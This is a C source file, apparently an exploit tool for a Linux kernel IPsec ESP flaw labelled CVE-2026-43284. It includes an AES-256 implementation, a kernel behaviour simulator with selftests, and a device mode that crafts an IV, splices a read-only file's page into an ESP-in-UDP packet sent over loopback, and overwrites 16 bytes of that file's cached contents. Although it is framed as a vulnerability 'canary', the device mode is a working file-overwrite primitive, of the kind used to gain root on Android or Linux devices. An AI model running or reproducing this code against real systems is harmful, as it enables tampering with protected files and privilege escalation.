/*
 * p1canary - DirtyFrag Legacy P1 CBC write engine + v5.4 esp_input simulator.
 *
 * Proves the CVE-2026-43284 write primitive math and packet layout OFFLINE
 * (host selftest), and later performs the real single-block write on device
 * once an inbound ESP SA exists (created via Android IpSecManager - public
 * API 28+, no permission required).
 *
 * Kernel model (reference/linux-v5.4/esp4.c, verified):
 *   - esp_input(): pskb_may_pull(esph+iv=24), !cloned/nonlinear -> skip_cow
 *     (esp4.c:726-730) => aead decrypt writes IN PLACE into shared frags
 *     (the spliced file page).
 *   - authenc(digest_null, cbc(aes)) cipher-only ESP: IV = first 16 bytes
 *     after esph, ciphertext = the spliced 16-byte file block (C1).
 *   - P1 = DEC(C1) XOR IV  =>  IV = DEC(key, current) XOR desired.
 *   - esp_input_done2 (esp4.c:579) runs AFTER crypto and only then trims the
 *     trailer (padlen=pt[14], nexthdr=pt[15], esp4.c:534-571). A "bad"
 *     padlen cannot undo the already-written page: write-before-trim.
 *   - Patched (backported) kernel: skb_cow_data copies first => the write
 *     lands on the copy, file page untouched => SIM_PATCHED.
 *
 * Builds:
 *   host:   gcc -O2 -Wall -Wextra -std=c99 -o p1canary p1canary.c
 *   arm64:  python3 -m ziglang cc -target aarch64-linux-musl -static -O2 \
 *               -Wall -Wl,--strip-all -o p1canary-arm64 p1canary.c
 *
 * Run:
 *   ./p1canary --selftest
 *   p1canary --encap-port P --sender-port P --spi N --aes-key HEX32 \
 *            --write /data/local/tmp/p1.bin 16 HEX32
 */

#define _GNU_SOURCE   /* pread, splice, vmsplice */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/* ------------------------------------------------------------------ */
/* AES-256 (FIPS-197). Tables generated at runtime: sbox[i] = affine   */
/* transform of the GF(2^8) multiplicative inverse of i (mod 0x11b).   */
/* Verified by the FIPS-197 C.3 known-answer test in --selftest.       */
/* ------------------------------------------------------------------ */

static uint8_t sbox[256], rsbox[256];
static int tables_ready = 0;

static uint8_t gmul(uint8_t a, uint8_t b)
{
    uint8_t p = 0;
    while (b) {
        if (b & 1) p ^= a;
        uint8_t hi = (uint8_t)(a & 0x80);
        a = (uint8_t)(a << 1);
        if (hi) a ^= 0x1b;
        b >>= 1;
    }
    return p;
}

static uint8_t gpow(uint8_t a, unsigned n)
{
    uint8_t r = 1;
    while (n) {
        if (n & 1) r = gmul(r, a);
        a = gmul(a, a);
        n >>= 1;
    }
    return r;
}

static uint8_t ginv(uint8_t a)
{
    return a ? gpow(a, 254) : 0;
}

static uint8_t rotl8(uint8_t v, unsigned n)
{
    return (uint8_t)((v << n) | (v >> (8 - n)));
}

static void aes_tables_init(void)
{
    if (tables_ready) return;
    for (int i = 0; i < 256; i++) {
        uint8_t inv = ginv((uint8_t)i);
        uint8_t s = inv;
        s ^= rotl8(inv, 1);
        s ^= rotl8(inv, 2);
        s ^= rotl8(inv, 3);
        s ^= rotl8(inv, 4);
        s ^= 0x63;
        sbox[i] = s;
    }
    for (int i = 0; i < 256; i++)
        rsbox[sbox[i]] = (uint8_t)i;
    tables_ready = 1;
}

static uint8_t rcon_update(uint8_t r)
{
    return (uint8_t)((r << 1) ^ ((r & 0x80) ? 0x1b : 0));
}

/* 15 round keys (16 bytes each) for AES-256 (Nr=14). */
static void aes256_expand(const uint8_t key[32], uint8_t rk[15][16])
{
    uint8_t w[60][4];
    uint8_t rcon = 0x01;

    memcpy(w, key, 32);
    for (int i = 8; i < 60; i++) {
        uint8_t t[4];
        memcpy(t, w[i - 1], 4);
        if (i % 8 == 0) {
            uint8_t tmp = t[0];
            t[0] = sbox[t[1]];
            t[1] = sbox[t[2]];
            t[2] = sbox[t[3]];
            t[3] = sbox[tmp];
            t[0] ^= rcon;
            rcon = rcon_update(rcon);
        } else if (i % 8 == 4) {
            for (int j = 0; j < 4; j++)
                t[j] = sbox[t[j]];
        }
        for (int j = 0; j < 4; j++)
            w[i][j] = (uint8_t)(w[i - 8][j] ^ t[j]);
    }
    for (int r = 0; r < 15; r++)
        memcpy(rk[r], w[4 * r], 16);
}

static void add_round_key(uint8_t st[16], const uint8_t rk[16])
{
    for (int i = 0; i < 16; i++)
        st[i] ^= rk[i];
}

static void sub_bytes(uint8_t st[16])
{
    for (int i = 0; i < 16; i++)
        st[i] = sbox[st[i]];
}

static void inv_sub_bytes(uint8_t st[16])
{
    for (int i = 0; i < 16; i++)
        st[i] = rsbox[st[i]];
}

/* state index = 4*col + row (FIPS-197 byte order). */
static void shift_rows(uint8_t st[16])
{
    uint8_t t[16];
    memcpy(t, st, 16);
    for (int row = 0; row < 4; row++)
        for (int col = 0; col < 4; col++)
            st[4 * col + row] = t[4 * ((col + row) % 4) + row];
}

static void inv_shift_rows(uint8_t st[16])
{
    uint8_t t[16];
    memcpy(t, st, 16);
    for (int row = 0; row < 4; row++)
        for (int col = 0; col < 4; col++)
            st[4 * col + row] = t[4 * ((col + 4 - row) % 4) + row];
}

static void mix_columns(uint8_t st[16])
{
    for (int c = 0; c < 4; c++) {
        uint8_t *p = st + 4 * c;
        uint8_t a0 = p[0], a1 = p[1], a2 = p[2], a3 = p[3];
        p[0] = (uint8_t)(gmul(a0, 2) ^ gmul(a1, 3) ^ a2 ^ a3);
        p[1] = (uint8_t)(a0 ^ gmul(a1, 2) ^ gmul(a2, 3) ^ a3);
        p[2] = (uint8_t)(a0 ^ a1 ^ gmul(a2, 2) ^ gmul(a3, 3));
        p[3] = (uint8_t)(gmul(a0, 3) ^ a1 ^ a2 ^ gmul(a3, 2));
    }
}

static void inv_mix_columns(uint8_t st[16])
{
    for (int c = 0; c < 4; c++) {
        uint8_t *p = st + 4 * c;
        uint8_t a0 = p[0], a1 = p[1], a2 = p[2], a3 = p[3];
        p[0] = (uint8_t)(gmul(a0, 14) ^ gmul(a1, 11) ^ gmul(a2, 13) ^ gmul(a3, 9));
        p[1] = (uint8_t)(gmul(a0, 9) ^ gmul(a1, 14) ^ gmul(a2, 11) ^ gmul(a3, 13));
        p[2] = (uint8_t)(gmul(a0, 13) ^ gmul(a1, 9) ^ gmul(a2, 14) ^ gmul(a3, 11));
        p[3] = (uint8_t)(gmul(a0, 11) ^ gmul(a1, 13) ^ gmul(a2, 9) ^ gmul(a3, 14));
    }
}

static void aes256_encrypt_block(const uint8_t key[32],
                                 const uint8_t in[16], uint8_t out[16])
{
    uint8_t rk[15][16];
    uint8_t st[16];
    aes256_expand(key, rk);
    memcpy(st, in, 16);
    add_round_key(st, rk[0]);
    for (int r = 1; r <= 13; r++) {
        sub_bytes(st);
        shift_rows(st);
        mix_columns(st);
        add_round_key(st, rk[r]);
    }
    sub_bytes(st);
    shift_rows(st);
    add_round_key(st, rk[14]);
    memcpy(out, st, 16);
}

static void aes256_decrypt_block(const uint8_t key[32],
                                 const uint8_t in[16], uint8_t out[16])
{
    uint8_t rk[15][16];
    uint8_t st[16];
    aes256_expand(key, rk);
    memcpy(st, in, 16);
    add_round_key(st, rk[14]);
    for (int r = 13; r >= 1; r--) {
        inv_shift_rows(st);
        inv_sub_bytes(st);
        add_round_key(st, rk[r]);
        inv_mix_columns(st);
    }
    inv_shift_rows(st);
    inv_sub_bytes(st);
    add_round_key(st, rk[0]);
    memcpy(out, st, 16);
}

/* One AES-CBC decrypt step: P = DEC(C) XOR IV. */
static void cbc_decrypt_block(const uint8_t key[32], const uint8_t iv[16],
                              const uint8_t c[16], uint8_t p[16])
{
    uint8_t dec[16];
    aes256_decrypt_block(key, c, dec);
    for (int i = 0; i < 16; i++)
        p[i] = (uint8_t)(dec[i] ^ iv[i]);
}

/* One AES-CBC encrypt step: C = ENC(P XOR prev). */
static void cbc_encrypt_block(const uint8_t key[32], const uint8_t prev[16],
                              const uint8_t p[16], uint8_t c[16])
{
    uint8_t x[16];
    for (int i = 0; i < 16; i++)
        x[i] = (uint8_t)(p[i] ^ prev[i]);
    aes256_encrypt_block(key, x, c);
}

/* ------------------------------------------------------------------ */
/* P1 engine: IV formula + 40-byte packet builder (DFRoot layout).    */
/*   [SPI 4][Seq 4][IV 16][file block 16] = 40 bytes UDP payload      */
/* ------------------------------------------------------------------ */

static uint32_t be32(const uint8_t *p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

static void put_be32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)(v >> 24);
    p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8);
    p[3] = (uint8_t)v;
}

/*
 * IV = AES-256-ECB-DEC(key, current16) XOR desired16
 * so that kernel CBC decrypt writes: DEC(current) XOR IV = desired.
 */
static void compute_iv(const uint8_t key[32], const uint8_t current[16],
                       const uint8_t desired[16], uint8_t iv[16])
{
    uint8_t dec[16];
    aes256_decrypt_block(key, current, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = (uint8_t)(dec[i] ^ desired[i]);
}

static void build_packet(uint8_t pkt[40], uint32_t spi, uint32_t seq,
                         const uint8_t iv[16])
{
    put_be32(pkt + 0, spi);
    put_be32(pkt + 4, seq);
    memcpy(pkt + 8, iv, 16);
    /* bytes 24..39 = ciphertext = spliced file page; left zero here,
       the simulator / device splice supplies the real file block. */
    memset(pkt + 24, 0, 16);
}

/* ------------------------------------------------------------------ */
/* v5.4 esp_input simulator                                           */
/* ------------------------------------------------------------------ */

typedef struct {
    uint8_t key[32];
    uint32_t spi;
    uint32_t last_seq;   /* anti-replay: highest accepted seq (0 = none) */
    int vulnerable;      /* 1 = v5.4 skip_cow in-place, 0 = backported cow */
    unsigned long accepted;
    unsigned long writes;
} sim_sa_t;

typedef enum {
    SIM_OK = 0,       /* write landed in the file page (vulnerable)       */
    SIM_BAD_SPI,      /* no SA for this SPI; packet dropped, no write     */
    SIM_REPLAY,       /* seq <= last_seq; dropped before crypto, no write */
    SIM_PATCHED       /* cow-copy kernel: crypto ran, file page untouched */
} sim_rc_t;

static const char *rc_name(sim_rc_t rc)
{
    switch (rc) {
    case SIM_OK:       return "OK(written)";
    case SIM_BAD_SPI:  return "BAD_SPI";
    case SIM_REPLAY:   return "REPLAY";
    case SIM_PATCHED:  return "PATCHED(no write)";
    }
    return "?";
}

/*
 * Model one inbound 40-byte ESP-in-UDP payload against the SA.
 * `file` plays the role of the spliced page-cache page (the canary file
 * block). `note` receives the trailer analysis (esp_remove_trailer).
 */
static sim_rc_t sim_esp_input(sim_sa_t *sa, const uint8_t pkt[40],
                              uint8_t file[16], char *note, size_t ncap)
{
    uint32_t spi = be32(pkt);
    uint32_t seq = be32(pkt + 4);

    if (note && ncap) note[0] = '\0';

    if (spi != sa->spi) {
        if (note) snprintf(note, ncap, "xfrm: no state for spi=0x%x", spi);
        return SIM_BAD_SPI;
    }
    /* simplified single-packet replay check (real window >= 1 here) */
    if (seq <= sa->last_seq) {
        if (note) snprintf(note, ncap, "xfrm: replay seq=%u <= %u",
                           seq, sa->last_seq);
        return SIM_REPLAY;
    }

    /* pskb_may_pull(esph+iv): gift region must be contiguous 24 bytes.
       Layout invariant: cipher starts at offset 24, 16-byte aligned. */
    const uint8_t *iv = pkt + 8;
    const uint8_t *c = pkt + 24;
    uint8_t pt[16];
    cbc_decrypt_block(sa->key, iv, c, pt);

    /* crypto completed -> page (or its cow copy) now holds pt.
       esp_input_done2 -> esp_remove_trailer runs only afterwards:
       padlen = pt[14], nexthdr = pt[15]; error cannot undo the write. */
    int padlen = pt[14];
    int nexthdr = pt[15];
    int trim_ok = (16 >= padlen + 2 + 0 /* alen: digest_null */);
    if (note) {
        snprintf(note, ncap,
                 "trim: padlen=%d nexthdr=0x%02x -> %s (write already done)",
                 padlen, nexthdr, trim_ok ? "ok" : "ERR(garbage) - persists");
    }

    sa->last_seq = seq;
    sa->accepted++;

    if (sa->vulnerable) {
        memcpy(file, pt, 16);
        sa->writes++;
        return SIM_OK;
    }
    return SIM_PATCHED;   /* cow copy: pt went to the copy, not `file` */
}

/* ------------------------------------------------------------------ */
/* selftest                                                            */
/* ------------------------------------------------------------------ */

static int g_fail = 0;

static void check(int ok, const char *name)
{
    printf("[%s] %s\n", ok ? "PASS" : "FAIL", name);
    if (!ok) g_fail++;
}

static uint32_t rng_state = 0xC0FFEE42;

static uint32_t rnd32(void)
{
    /* xorshift32 - deterministic selftest */
    uint32_t x = rng_state;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    rng_state = x;
    return x;
}

static void rnd_bytes(uint8_t *p, size_t n)
{
    for (size_t i = 0; i < n; i++)
        p[i] = (uint8_t)(rnd32() >> 24);
}

/* Long-running stress: N random IV roundtrips + N/10 multi-block sessions
 * with fault injection (wrong SPI / replay) sprinkled in. Deterministic. */
static int stress_test(unsigned long n)
{
    unsigned long i, ok_rounds = 0, ok_sessions = 0, injected = 0;
    char note[128];
    uint8_t key[32];

    printf("== p1canary stress: %lu vectors ==\n", n);
    rnd_bytes(key, 32);

    for (i = 0; i < n; i++) {
        uint8_t cur[16], des[16], iv[16], pkt[40], file[16];
        rnd_bytes(cur, 16);
        rnd_bytes(des, 16);
        compute_iv(key, cur, des, iv);
        build_packet(pkt, 0x77777777, (uint32_t)(i + 1), iv);
        memcpy(pkt + 24, cur, 16);
        memcpy(file, cur, 16);
        sim_sa_t sa;
        memset(&sa, 0, sizeof sa);
        memcpy(sa.key, key, 32);
        sa.spi = 0x77777777;
        sa.vulnerable = 1;

        /* fault injection every 64th vector: bad SPI then replay */
        if ((i & 63UL) == 63UL) {
            uint8_t save[16];
            memcpy(save, file, 16);
            pkt[0] ^= 0xff;                       /* corrupt SPI */
            if (sim_esp_input(&sa, pkt, file, note, sizeof note) != SIM_BAD_SPI)
                return fprintf(stderr, "stress: bad-spi detect failed at %lu\n", i), 1;
            pkt[0] ^= 0xff;
            if (sim_esp_input(&sa, pkt, file, note, sizeof note) != SIM_OK)
                return fprintf(stderr, "stress: first write failed at %lu\n", i), 1;
            if (sim_esp_input(&sa, pkt, file, note, sizeof note) != SIM_REPLAY)
                return fprintf(stderr, "stress: replay detect failed at %lu\n", i), 1;
            if (memcmp(file, des, 16) != 0)
                return fprintf(stderr, "stress: content corrupt at %lu\n", i), 1;
            injected++;
            (void)save;
            continue;
        }
        if (sim_esp_input(&sa, pkt, file, note, sizeof note) != SIM_OK ||
            memcmp(file, des, 16) != 0)
            return fprintf(stderr, "stress: roundtrip failed at %lu\n", i), 1;
        ok_rounds++;
    }

    /* multi-block sessions */
    unsigned long sessions = n / 10 + 1;
    for (i = 0; i < sessions; i++) {
        sim_sa_t sa;
        memset(&sa, 0, sizeof sa);
        rnd_bytes(sa.key, 32);
        sa.spi = (uint32_t)(0x10000000UL + i);
        sa.vulnerable = 1;
        uint8_t file[16];
        rnd_bytes(file, 16);
        uint32_t s;
        for (s = 1; s <= 5; s++) {
            uint8_t des[16], iv[16], pkt[40];
            rnd_bytes(des, 16);
            compute_iv(sa.key, file, des, iv);
            build_packet(pkt, sa.spi, s, iv);
            memcpy(pkt + 24, file, 16);
            if (sim_esp_input(&sa, pkt, file, note, sizeof note) != SIM_OK ||
                memcmp(file, des, 16) != 0)
                return fprintf(stderr, "stress: session %lu block %u failed\n",
                               i, s), 1;
        }
        ok_sessions++;
    }

    printf("STRESS PASS: %lu rounds, %lu sessions (5 blocks each), "
           "%lu fault injections\n", ok_rounds, ok_sessions, injected);
    return 0;
}

static int selftest(void)
{
    char buf[256];

    printf("== p1canary selftest (v5.4 esp_input simulator) ==\n");

    /* 1+2: FIPS-197 Appendix C.3 AES-256 known-answer test */
    {
        const uint8_t key[32] = {
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f,
            0x10,0x11,0x12,0x13,0x14,0x15,0x16,0x17,
            0x18,0x19,0x1a,0x1b,0x1c,0x1d,0x1e,0x1f
        };
        const uint8_t pt[16] = {
            0x00,0x11,0x22,0x33,0x44,0x55,0x66,0x77,
            0x88,0x99,0xaa,0xbb,0xcc,0xdd,0xee,0xff
        };
        const uint8_t expect_ct[16] = {
            0x8e,0xa2,0xb7,0xca,0x51,0x67,0x45,0xbf,
            0xea,0xfc,0x49,0x90,0x4b,0x49,0x60,0x89
        };
        uint8_t ct[16], back[16];
        aes256_encrypt_block(key, pt, ct);
        check(memcmp(ct, expect_ct, 16) == 0,
              "AES-256 FIPS-197 KAT encrypt");
        aes256_decrypt_block(key, ct, back);
        check(memcmp(back, pt, 16) == 0,
              "AES-256 FIPS-197 KAT decrypt");
    }

    /* 3: IV formula roundtrip through the simulator, 1000 random vectors */
    {
        int ok = 1;
        for (int i = 0; i < 1000 && ok; i++) {
            uint8_t key[32], cur[16], des[16], iv[16], pkt[40], file[16];
            char note[128];
            rnd_bytes(key, 32);
            rnd_bytes(cur, 16);
            rnd_bytes(des, 16);
            compute_iv(key, cur, des, iv);
            build_packet(pkt, 0x12345678, (uint32_t)(i + 1), iv);
            memcpy(pkt + 24, cur, 16);   /* ciphertext = current file block */
            memcpy(file, cur, 16);
            sim_sa_t sa;
            memset(&sa, 0, sizeof sa);
            memcpy(sa.key, key, 32);
            sa.spi = 0x12345678;
            sa.vulnerable = 1;
            sim_rc_t rc = sim_esp_input(&sa, pkt, file, note, sizeof note);
            if (rc != SIM_OK || memcmp(file, des, 16) != 0)
                ok = 0;
        }
        check(ok, "CBC IV formula -> desired (1000 random vectors)");
    }

    /* 4: packet layout invariants.
       NOTE: cipher offset 24 = esph(8)+IV(16) is NOT 16-byte aligned and
       does not need to be: esp_input pulls esph+IV into linear first, and
       the crypto walk handles arbitrary sg offsets. The real invariants
       are: cipher LENGTH is a multiple of the block size, and pskb_may_pull
       finds a contiguous 24-byte gift region. */
    {
        uint8_t pkt[40];
        uint8_t iv[16];
        memset(iv, 0x5a, 16);
        build_packet(pkt, 0xaabbccdd, 7, iv);
        int cipher_off = 24, cipher_len = 16;
        int ok = (be32(pkt) == 0xaabbccdd) &&
                 (be32(pkt + 4) == 7) &&
                 (memcmp(pkt + 8, iv, 16) == 0) &&
                 (cipher_off == 8 + 16) &&
                 (cipher_len % 16 == 0) &&
                 (cipher_off + cipher_len == (int)sizeof pkt);
        check(ok, "layout: [SPI4|Seq4|IV16|file16]=40B, cipher len%16==0");
    }

    /* 5: SPI + replay guards drop the packet BEFORE crypto (no write) */
    {
        uint8_t key[32], cur[16], des[16], iv[16], pkt[40], file[16], before[16];
        char note[128];
        rnd_bytes(key, 32);
        rnd_bytes(cur, 16);
        rnd_bytes(des, 16);
        compute_iv(key, cur, des, iv);
        build_packet(pkt, 0x11111111, 1, iv);
        memcpy(pkt + 24, cur, 16);
        memcpy(file, cur, 16);
        memcpy(before, file, 16);

        sim_sa_t sa;
        memset(&sa, 0, sizeof sa);
        memcpy(sa.key, key, 32);
        sa.spi = 0x22222222;         /* mismatch */
        sa.vulnerable = 1;
        sim_rc_t rc1 = sim_esp_input(&sa, pkt, file, note, sizeof note);
        int ok = (rc1 == SIM_BAD_SPI) && memcmp(file, before, 16) == 0;

        sa.spi = 0x11111111;
        sa.last_seq = 5;             /* pkt seq = 1 -> replay */
        sim_rc_t rc2 = sim_esp_input(&sa, pkt, file, note, sizeof note);
        ok = ok && (rc2 == SIM_REPLAY) && memcmp(file, before, 16) == 0;
        check(ok, "guards: wrong SPI and replay seq drop with no write");
    }

    /* 6: vulnerable (v5.4 skip_cow) vs patched (backport cow) kernel */
    {
        uint8_t key[32], cur[16], des[16], iv[16], pkt[40], file[16];
        char note[128];
        rnd_bytes(key, 32);
        rnd_bytes(cur, 16);
        rnd_bytes(des, 16);
        compute_iv(key, cur, des, iv);
        build_packet(pkt, 0x33333333, 1, iv);
        memcpy(pkt + 24, cur, 16);

        sim_sa_t sa;
        memset(&sa, 0, sizeof sa);
        memcpy(sa.key, key, 32);
        sa.spi = 0x33333333;

        memcpy(file, cur, 16);
        sa.vulnerable = 1;
        sim_rc_t rc_v = sim_esp_input(&sa, pkt, file, note, sizeof note);
        int ok = (rc_v == SIM_OK) && memcmp(file, des, 16) == 0;

        memcpy(file, cur, 16);
        sa.vulnerable = 0;           /* backported kernel model */
        sa.last_seq = 0;
        sim_rc_t rc_p = sim_esp_input(&sa, pkt, file, note, sizeof note);
        ok = ok && (rc_p == SIM_PATCHED) && memcmp(file, cur, 16) == 0;
        check(ok, "model: vulnerable writes, patched(backport) does not");
        printf("       rc: vulnerable=%s patched=%s\n",
               rc_name(rc_v), rc_name(rc_p));
    }

    /* 6b: CBC chain roundtrip via the encrypt path (2 blocks) */
    {
        uint8_t key[32], iv[16], p1[16], p2[16], c1[16], c2[16];
        uint8_t r1[16], r2[16];
        rnd_bytes(key, 32);
        rnd_bytes(iv, 16);
        rnd_bytes(p1, 16);
        rnd_bytes(p2, 16);
        cbc_encrypt_block(key, iv, p1, c1);
        cbc_encrypt_block(key, c1, p2, c2);
        cbc_decrypt_block(key, iv, c1, r1);
        cbc_decrypt_block(key, c1, c2, r2);
        check(memcmp(r1, p1, 16) == 0 && memcmp(r2, p2, 16) == 0,
              "CBC chain: enc/dec 2-block roundtrip");
    }

    /* 7: write-before-trim: hostile padlen/nexthdr cannot undo the write
          (esp4.c:579 esp_input_done2 runs after crypto) */
    {
        uint8_t key[32], cur[16], des[16], iv[16], pkt[40], file[16];
        char note[128];
        rnd_bytes(key, 32);
        rnd_bytes(cur, 16);
        rnd_bytes(des, 16);
        des[14] = 0xff;              /* hostile padlen byte */
        des[15] = 0x11;              /* hostile nexthdr byte */
        compute_iv(key, cur, des, iv);
        build_packet(pkt, 0x44444444, 1, iv);
        memcpy(pkt + 24, cur, 16);
        memcpy(file, cur, 16);

        sim_sa_t sa;
        memset(&sa, 0, sizeof sa);
        memcpy(sa.key, key, 32);
        sa.spi = 0x44444444;
        sa.vulnerable = 1;
        sim_rc_t rc = sim_esp_input(&sa, pkt, file, note, sizeof note);
        int ok = (rc == SIM_OK) && (memcmp(file, des, 16) == 0) &&
                 (strstr(note, "persists") != NULL);
        snprintf(buf, sizeof buf, "write-before-trim (%s)", note);
        check(ok, "hostile trailer: trim errs but write persists");
        printf("       note: %s\n", note);
    }

    /* 8: sequential multi-block session (seq 1..3, like patch_file_cbc) */
    {
        int ok = 1;
        sim_sa_t sa;
        memset(&sa, 0, sizeof sa);
        rnd_bytes(sa.key, 32);
        sa.spi = 0x55555555;
        sa.vulnerable = 1;
        uint8_t file[16];
        rnd_bytes(file, 16);
        for (uint32_t s = 1; s <= 3 && ok; s++) {
            uint8_t des[16], iv[16], pkt[40];
            char note[128];
            rnd_bytes(des, 16);
            compute_iv(sa.key, file, des, iv);
            build_packet(pkt, sa.spi, s, iv);
            memcpy(pkt + 24, file, 16);
            sim_rc_t rc = sim_esp_input(&sa, pkt, file, note, sizeof note);
            if (rc != SIM_OK || memcmp(file, des, 16) != 0)
                ok = 0;
        }
        check(ok && sa.accepted == 3 && sa.writes == 3,
              "session: 3 sequential blocks (seq 1..3) all land");
    }

    if (g_fail == 0) {
        printf("SELFTEST PASS (all checks)\n");
        return 0;
    }
    printf("SELFTEST FAIL (%d checks failed)\n", g_fail);
    return 1;
}

/* ------------------------------------------------------------------ */
/* device mode: one real CBC write through the inbound ESP SA          */
/* ------------------------------------------------------------------ */

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len)
{
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static void print_hex(const char *label, const uint8_t *p, size_t n)
{
    printf("%s", label);
    for (size_t i = 0; i < n; i++)
        printf("%02x", p[i]);
    printf("\n");
}

static int device_write(uint32_t spi, uint32_t seq, const uint8_t key[32],
                        int encap_port, int sender_port,
                        const char *path, off_t offset,
                        const uint8_t desired[16])
{
    int rc = 1;
    int fd = -1, pfd[2] = {-1, -1}, sk = -1;
    uint8_t cur[16], iv[16], pkt[40], verify[16];

    fd = open(path, O_RDONLY);
    if (fd < 0) {
        printf("open %s: %s\n", path, strerror(errno));
        goto out;
    }
    if (pread(fd, cur, 16, offset) != 16) {
        printf("pread %s@0x%lx: %s\n", path, (long)offset, strerror(errno));
        goto out;
    }
    print_hex("current: ", cur, 16);
    print_hex("desired: ", desired, 16);

    compute_iv(key, cur, desired, iv);
    build_packet(pkt, spi, seq, iv);
    memcpy(pkt + 24, cur, 16);   /* ciphertext block = file content */

    sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk < 0) { printf("socket: %s\n", strerror(errno)); goto out; }
    int one = 1;
    setsockopt(sk, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)sender_port),
        .sin_addr = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (bind(sk, (struct sockaddr *)&src, sizeof src) < 0) {
        printf("bind :%d: %s\n", sender_port, strerror(errno));
        goto out;
    }
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)encap_port),
        .sin_addr = {.s_addr = htonl(INADDR_LOOPBACK)},
    };
    if (connect(sk, (struct sockaddr *)&dst, sizeof dst) < 0) {
        printf("connect :%d: %s\n", encap_port, strerror(errno));
        goto out;
    }

    if (pipe(pfd) < 0) { printf("pipe: %s\n", strerror(errno)); goto out; }

    struct iovec iov = {.iov_base = pkt, .iov_len = 24};
    if (vmsplice(pfd[1], &iov, 1, 0) != 24) {
        printf("vmsplice hdr: %s\n", strerror(errno));
        goto out;
    }
    off_t off = offset;
    if (splice(fd, &off, pfd[1], NULL, 16, 0) != 16) {
        printf("splice file: %s\n", strerror(errno));
        goto out;
    }
    ssize_t sent = splice(pfd[0], NULL, sk, NULL, 40, 0);
    if (sent != 40) {
        printf("splice->udp: %zd (%s)\n", sent, strerror(errno));
        goto out;
    }
    printf("sent: 40-byte ESP-in-UDP payload (spi=0x%x seq=%u)\n", spi, seq);

    if (pread(fd, verify, 16, offset) != 16) {
        printf("verify pread failed\n");
        goto out;
    }
    print_hex("after:   ", verify, 16);
    if (memcmp(verify, desired, 16) == 0) {
        printf("P1 CANARY PASS: file page modified as desired\n");
        rc = 0;
    } else {
        printf("P1 CANARY FAIL: file unchanged or wrong bytes\n");
        printf("  => kernel likely backported the fix (or SA not applied)\n");
        rc = 2;
    }

out:
    if (fd >= 0) close(fd);
    if (pfd[0] >= 0) close(pfd[0]);
    if (pfd[1] >= 0) close(pfd[1]);
    if (sk >= 0) close(sk);
    return rc;
}

static void usage(const char *argv0)
{
    fprintf(stderr,
        "usage:\n"
        "  %s --selftest\n"
        "  %s --encap-port N --sender-port N --spi N --aes-key HEX32 \\\n"
        "     --write FILE OFFSET DESIRED_HEX32\n"
        "  %s --verify FILE OFFSET EXPECTED_HEX32\n",
        argv0, argv0, argv0);
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    aes_tables_init();

    if (argc < 2) { usage(argv[0]); return 2; }

    if (!strcmp(argv[1], "--selftest"))
        return selftest();

    if (!strcmp(argv[1], "--stress")) {
        unsigned long n = 100000;
        if (argc > 2) n = strtoul(argv[2], NULL, 0);
        if (n < 1000) n = 1000;
        return stress_test(n);
    }

    if (!strcmp(argv[1], "--verify")) {
        if (argc != 5) { usage(argv[0]); return 2; }
        uint8_t expect[16], got[16];
        if (hex_to_bytes(argv[4], expect, 16)) {
            printf("bad expected hex\n");
            return 2;
        }
        int fd = open(argv[2], O_RDONLY);
        if (fd < 0) { printf("open: %s\n", strerror(errno)); return 2; }
        off_t off = (off_t)atoll(argv[3]);
        ssize_t n = pread(fd, got, 16, off);
        close(fd);
        if (n != 16) { printf("pread failed\n"); return 2; }
        print_hex("file: ", got, 16);
        print_hex("want: ", expect, 16);
        if (memcmp(got, expect, 16) == 0) {
            printf("VERIFY PASS\n");
            return 0;
        }
        printf("VERIFY FAIL\n");
        return 1;
    }

    /* generic parse for --write (option order flexible) */
    {
        int encap_port = 0, sender_port = 0;
        uint32_t spi = 0;
        uint8_t key[32];
        int have_key = 0;
        const char *write_path = NULL;
        off_t write_off = 0;
        uint8_t desired[16];
        int have_desired = 0;
        uint32_t seq = 1;

        for (int i = 1; i < argc; i++) {
            const char *a = argv[i];
            if (!strcmp(a, "--encap-port") && i + 1 < argc)
                encap_port = atoi(argv[++i]);
            else if (!strcmp(a, "--sender-port") && i + 1 < argc)
                sender_port = atoi(argv[++i]);
            else if (!strcmp(a, "--spi") && i + 1 < argc)
                spi = (uint32_t)strtoul(argv[++i], NULL, 0);
            else if (!strcmp(a, "--seq") && i + 1 < argc)
                seq = (uint32_t)strtoul(argv[++i], NULL, 0);
            else if (!strcmp(a, "--aes-key") && i + 1 < argc)
                have_key = hex_to_bytes(argv[++i], key, 32) == 0;
            else if (!strcmp(a, "--write") && i + 2 < argc) {
                write_path = argv[++i];
                write_off = (off_t)atoll(argv[++i]);
                if (i + 1 < argc &&
                    hex_to_bytes(argv[i + 1], desired, 16) == 0) {
                    i++;
                    have_desired = 1;
                }
            } else {
                usage(argv[0]);
                return 2;
            }
        }
        if (!encap_port || !sender_port || !spi || !have_key ||
            !write_path || !have_desired) {
            usage(argv[0]);
            return 2;
        }
        return device_write(spi, seq, key, encap_port, sender_port,
                            write_path, write_off, desired);
    }
}
